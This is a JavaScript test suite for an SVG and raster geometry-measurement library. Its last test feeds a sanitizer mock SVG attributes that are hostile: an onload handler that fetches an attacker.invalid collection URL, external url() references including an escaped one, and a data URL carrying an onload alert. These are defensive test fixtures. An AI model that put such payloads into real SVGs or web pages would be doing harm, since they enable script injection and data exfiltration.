import test from "node:test";
import assert from "node:assert/strict";
import {
  decodeSvgDataUrl,
  parseSvgViewport,
  measureSvgAsset,
  measureRasterAsset,
  parseSvgPathBounds,
  measureVectorElements,
  measurePresetBounds,
  measureRendererContentBounds,
  measureRasterAlphaBounds,
  measureTypography,
  createGeometryProviderRegistry,
  createDefaultGeometryProviderRegistry,
} from "../js/scene/geometry/index.js";
import { sanitizeSvgMeasurementClone } from "../js/scene/geometry/measure-svg-dom.js";
import { registrationFrame } from "../js/scene/presets/definitions/registration-frame.js";
import { titlePlate } from "../js/scene/presets/definitions/title-plate.js";

test("parses SVG viewBox coordinates and intrinsic viewport units", () => {
  const result = parseSvgViewport(
    '<svg xmlns="http://www.w3.org/2000/svg" width="2in" height="25.4mm" viewBox="-10 5 200 100"></svg>',
  );
  assert.deepEqual(result.viewport, { width: 192, height: 96 });
  assert.deepEqual(result.sourceBounds, {
    x: -10,
    y: 5,
    width: 200,
    height: 100,
  });
  assert.equal(result.aspectRatio, 2);
});

test("derives missing SVG viewport dimensions from viewBox and rejects unresolved viewports", () => {
  const result = parseSvgViewport(
    '<svg viewBox="0 0 640 360" width="100%"></svg>',
  );
  assert.deepEqual(result.viewport, { width: 640, height: 360 });
  assert.equal(result.dimensionsFromViewBox, true);
  assert.throws(
    () => parseSvgViewport('<svg width="100%" height="100%"></svg>'),
    /viewBox/i,
  );
  assert.throws(
    () => parseSvgViewport('<svg viewBox="0 0 0 100"></svg>'),
    /viewBox/i,
  );
});

test("decodes SVG data URLs and measures SVG asset viewport without DOM dependencies", () => {
  const source = '<svg width="640" height="360" viewBox="10 20 640 360"></svg>';
  const encoded =
    "data:image/svg+xml;charset=utf-8," + encodeURIComponent(source);
  assert.equal(decodeSvgDataUrl(encoded), source);
  const base64 = "data:image/svg+xml;base64," + btoa(source);
  assert.equal(decodeSvgDataUrl(base64), source);
  const measured = measureSvgAsset({
    kind: "vector",
    mimeType: "image/svg+xml",
    data: encoded,
  });
  assert.deepEqual(measured.sourceBounds, {
    x: 10,
    y: 20,
    width: 640,
    height: 360,
  });
  assert.equal(measured.visualBounds, null);
  assert.equal(measured.complete, false);
  const contentMeasured = measureSvgAsset(
    { kind: "vector", mimeType: "image/svg+xml", data: encoded },
    {
      measureDocument: () => ({
        visualBounds: { x: 20, y: 30, width: 200, height: 100 },
        complete: true,
        source: "test-svg-adapter",
      }),
    },
  );
  assert.deepEqual(contentMeasured.visualBounds, {
    x: 20,
    y: 30,
    width: 200,
    height: 100,
  });
  assert.equal(contentMeasured.complete, true);
  assert.throws(
    () =>
      measureSvgAsset({ kind: "image", mimeType: "image/png", data: encoded }),
    /SVG asset/i,
  );
});

test("measures raster dimensions through an injected decoder adapter", async () => {
  const asset = {
    kind: "image",
    mimeType: "image/png",
    data: "data:image/png;base64,AA==",
  };
  const pixels = new Uint8ClampedArray(4 * 3 * 4);
  pixels[(1 * 4 + 1) * 4 + 3] = 255;
  pixels[(2 * 4 + 2) * 4 + 3] = 128;
  const measured = await measureRasterAsset(asset, {
    decodeImage: async () => ({ width: 4, height: 3, data: pixels }),
  });
  assert.deepEqual(measured.alphaBounds, { x: 1, y: 1, width: 2, height: 2 });
  assert.equal(measured.visualComplete, true);
  assert.deepEqual(measured.sourceBounds, { x: 0, y: 0, width: 4, height: 3 });
  assert.equal(measured.aspectRatio, 4 / 3);
  const intrinsic = await measureRasterAsset(asset, {
    decodeImage: async () => ({ naturalWidth: 2048, naturalHeight: 1024 }),
  });
  assert.deepEqual(intrinsic.sourceBounds, {
    x: 0,
    y: 0,
    width: 2048,
    height: 1024,
  });
  assert.equal(intrinsic.aspectRatio, 2);
  await assert.rejects(() => measureRasterAsset(asset), /decode adapter/i);
  await assert.rejects(
    () =>
      measureRasterAsset(asset, {
        decodeImage: async () => ({ width: 0, height: 10 }),
      }),
    /width/i,
  );
});

test("parses line and quadratic/cubic SVG path control hulls conservatively", () => {
  const quadratic = parseSvgPathBounds("M 10 20 Q 50 100 90 20");
  assert.deepEqual(quadratic, {
    x: 10,
    y: 20,
    width: 80,
    height: 80,
    basis: "control-point-hull",
    conservative: true,
  });
  const cubic = parseSvgPathBounds("M0 0 C10 100 90 100 100 0");
  assert.deepEqual(cubic, {
    x: 0,
    y: 0,
    width: 100,
    height: 100,
    basis: "control-point-hull",
    conservative: true,
  });
  assert.equal(parseSvgPathBounds("M0 0 A20 20 0 0 1 40 40"), null);
});

test("measures vector primitives, strokes and fallback typography without claiming exact text metrics", () => {
  const measured = measureVectorElements([
    {
      type: "rect",
      x: 10,
      y: 20,
      width: 100,
      height: 50,
      stroke: "#fff",
      strokeWidth: 2,
    },
    { type: "circle", cx: 180, cy: 60, r: 20 },
    { type: "text", x: 30, y: 150, text: "HENKEI", fontSize: 20 },
  ]);
  assert.equal(measured.complete, true);
  assert.equal(measured.approximate, true);
  assert.deepEqual(measured.visualBounds, {
    x: 9,
    y: 19,
    width: 191,
    height: 135,
  });
  const exact = measureVectorElements(
    [{ type: "text", x: 100, y: 100, text: "abc", fontSize: 24 }],
    {
      textMetrics: () => ({
        width: 42,
        actualBoundingBoxLeft: 1,
        actualBoundingBoxRight: 41,
        actualBoundingBoxAscent: 18,
        actualBoundingBoxDescent: 5,
      }),
    },
  );
  assert.equal(exact.approximate, false);
  assert.deepEqual(exact.visualBounds, { x: 99, y: 82, width: 42, height: 23 });
});

test("incomplete path measurement returns no authoritative visual bounds", () => {
  const result = measureVectorElements([
    { type: "rect", x: 0, y: 0, width: 10, height: 10 },
    { type: "path", d: "M0 0 A20 20 0 0 1 40 40" },
  ]);
  assert.equal(result.complete, false);
  assert.equal(result.visualBounds, null);
  assert.ok(result.partialBounds);
  assert.equal(result.unsupported[0].type, "path");
});

test("measures registered vector presets and reports text-estimate quality", () => {
  const frame = measurePresetBounds(registrationFrame);
  assert.equal(frame.presetId, "registration-frame");
  assert.equal(frame.complete, true);
  assert.ok(frame.visualBounds.width > 0 && frame.visualBounds.height > 0);
  const title = measurePresetBounds(titlePlate, {
    parameters: { title: "HENKEI / 変形" },
  });
  assert.equal(title.complete, true);
  assert.equal(title.approximate, true);
  const exact = measurePresetBounds(titlePlate, {
    textMetrics: ({ text, fontSize }) => ({
      width: Array.from(text).length * fontSize * 0.5,
      actualBoundingBoxAscent: fontSize * 0.8,
      actualBoundingBoxDescent: fontSize * 0.2,
    }),
  });
  assert.equal(exact.approximate, false);
});

test("normalizes renderer-supplied visual and effect bounds as an explicit adapter contract", () => {
  const result = measureRendererContentBounds(
    ({ width, height }) => ({
      visualBounds: { x: 100, y: 200, width: width / 2, height: height / 3 },
      effectBounds: {
        x: 90,
        y: 190,
        width: width / 2 + 20,
        height: height / 3 + 20,
      },
      frameIndependent: false,
    }),
    { width: 1000, height: 600, frame: 12 },
  );
  assert.equal(result.available, true);
  assert.deepEqual(result.visualBounds, {
    x: 100,
    y: 200,
    width: 500,
    height: 200,
  });
  assert.deepEqual(result.effectBounds, {
    x: 90,
    y: 190,
    width: 520,
    height: 220,
  });
  assert.throws(
    () =>
      measureRendererContentBounds(
        () => ({ visualBounds: { x: -1, y: 0, width: 10, height: 10 } }),
        { width: 100, height: 100 },
      ),
    /fit inside/i,
  );
  assert.equal(
    measureRendererContentBounds(null, { width: 100, height: 100 }).available,
    false,
  );
});

test("scans alpha bounds with thresholds and handles fully transparent images", () => {
  const data = new Uint8ClampedArray(5 * 4 * 4);
  data[(1 * 5 + 1) * 4 + 3] = 8;
  data[(2 * 5 + 3) * 4 + 3] = 255;
  assert.deepEqual(
    measureRasterAlphaBounds(
      { width: 5, height: 4, data },
      { alphaThreshold: 10 },
    ).bounds,
    { x: 3, y: 2, width: 1, height: 1 },
  );
  assert.equal(
    measureRasterAlphaBounds(
      { width: 5, height: 4, data },
      { alphaThreshold: 255 },
    ).empty,
    true,
  );
  assert.throws(
    () =>
      measureRasterAlphaBounds({
        width: 5,
        height: 4,
        data: new Uint8Array(2),
      }),
    /length/i,
  );
});

test("measures multiline Japanese typography by grapheme with exact per-line metrics", () => {
  const calls = [];
  const result = measureTypography(
    {
      type: "text",
      x: 10,
      y: 30,
      text: "変形の\n実験室",
      fontSize: 20,
      lineHeight: 28,
      textAnchor: "middle",
    },
    {
      locale: "ja",
      textMetrics: ({ text }) => {
        calls.push(text);
        return {
          width: 60,
          actualBoundingBoxAscent: 16,
          actualBoundingBoxDescent: 4,
        };
      },
    },
  );
  assert.deepEqual(calls, ["変形の", "実験室"]);
  assert.equal(result.lineCount, 2);
  assert.equal(result.graphemeCount, 6);
  assert.equal(result.approximate, false);
  assert.deepEqual(result.bounds, { x: -20, y: 14, width: 60, height: 48 });
});

test("geometry provider registry resolves by priority and supports removal", async () => {
  const registry = createGeometryProviderRegistry();
  registry.register({
    id: "fallback",
    match: () => true,
    measure: () => "fallback",
  });
  registry.register({
    id: "specific",
    priority: 10,
    match: (target) => target.kind === "image",
    measure: () => "specific",
  });
  assert.equal(registry.resolve({ kind: "image" }).providerId, "specific");
  assert.equal(await registry.resolve({ kind: "image" }).measure(), "specific");
  assert.deepEqual(
    registry.list().map((item) => item.id),
    ["specific", "fallback"],
  );
  assert.throws(
    () =>
      registry.register({
        id: "specific",
        match: () => true,
        measure: () => null,
      }),
    /already registered/i,
  );
  const remove = registry.register({
    id: "temporary",
    match: () => false,
    measure: () => null,
  });
  remove();
  assert.equal(
    registry.list().some((item) => item.id === "temporary"),
    false,
  );
});

test("default registry identifies raster, SVG and native vector families", () => {
  const registry = createDefaultGeometryProviderRegistry({
    rasterDecoder: async () => ({
      width: 2,
      height: 2,
      data: new Uint8ClampedArray(16),
    }),
    svgMeasurer: () => ({
      visualBounds: null,
      complete: false,
      source: "test",
    }),
  });
  assert.equal(
    registry.resolve({ kind: "image", mimeType: "image/png" }).providerId,
    "raster-image",
  );
  assert.equal(
    registry.resolve({ kind: "vector", mimeType: "image/svg+xml" }).providerId,
    "svg-vector",
  );
  assert.equal(
    registry.resolve({ elements: [] }).providerId,
    "native-vector-elements",
  );
  assert.equal(registry.resolve({ kind: "other" }), null);
});

function mockElement(localName, attributes = {}, children = []) {
  const element = {
    localName,
    attributes: Object.entries(attributes).map(([name, value]) => ({
      name,
      value,
    })),
    children,
    parent: null,
    removeAttribute(name) {
      this.attributes = this.attributes.filter(
        (attribute) => attribute.name !== name,
      );
    },
    hasAttribute(name) {
      return this.attributes.some((attribute) => attribute.name === name);
    },
    getAttribute(name) {
      return (
        this.attributes.find((attribute) => attribute.name === name)?.value ??
        null
      );
    },
    remove() {
      if (this.parent)
        this.parent.children = this.parent.children.filter(
          (child) => child !== this,
        );
    },
    querySelectorAll(selector) {
      const nodes = [];
      const visit = (node) => {
        for (const child of node.children) {
          nodes.push(child);
          visit(child);
        }
      };
      visit(this);
      if (selector === "*") return nodes;
      const names = selector.split(",").map((name) => name.trim());
      return nodes.filter((node) => names.includes(node.localName));
    },
  };
  for (const child of children) child.parent = element;
  return element;
}

test("sanitizes SVG measurement clones against active content and external CSS resources", () => {
  const stylesheet = mockElement("style");
  const rect = mockElement("rect", {
    fill: "url(https://attacker.invalid/fill.svg#paint)",
    stroke: "url( '#local-stroke' )",
    style: "fill:url(#local-fill);color:red",
    mask: "u\\72l(https://attacker.invalid/mask.svg#mask)",
    onload: "fetch('https://attacker.invalid/collect')",
    href: "data:image/svg+xml,<svg onload='alert(1)'/>",
  });
  const image = mockElement("image", {
    href: "data:image/png;base64,AAAA",
    "xlink:href": "https://attacker.invalid/image.png",
  });
  const root = mockElement("svg", {}, [stylesheet, rect, image]);

  const removed = sanitizeSvgMeasurementClone(root);
  assert.deepEqual(
    removed.sort(),
    [
      "event-handler",
      "external-reference",
      "external-reference",
      "external-style-resource",
      "external-style-resource",
      "inline-style",
      "stylesheet",
    ].sort(),
  );
  assert.equal(
    root.querySelectorAll("*").some((element) => element.localName === "style"),
    false,
  );
  assert.equal(rect.hasAttribute("fill"), false);
  assert.equal(rect.hasAttribute("style"), false);
  assert.equal(rect.hasAttribute("onload"), false);
  assert.equal(rect.hasAttribute("href"), false);
  assert.equal(rect.getAttribute("stroke"), "url( '#local-stroke' )");
  assert.equal(image.getAttribute("href"), "data:image/png;base64,AAAA");
  assert.equal(image.hasAttribute("xlink:href"), false);
});
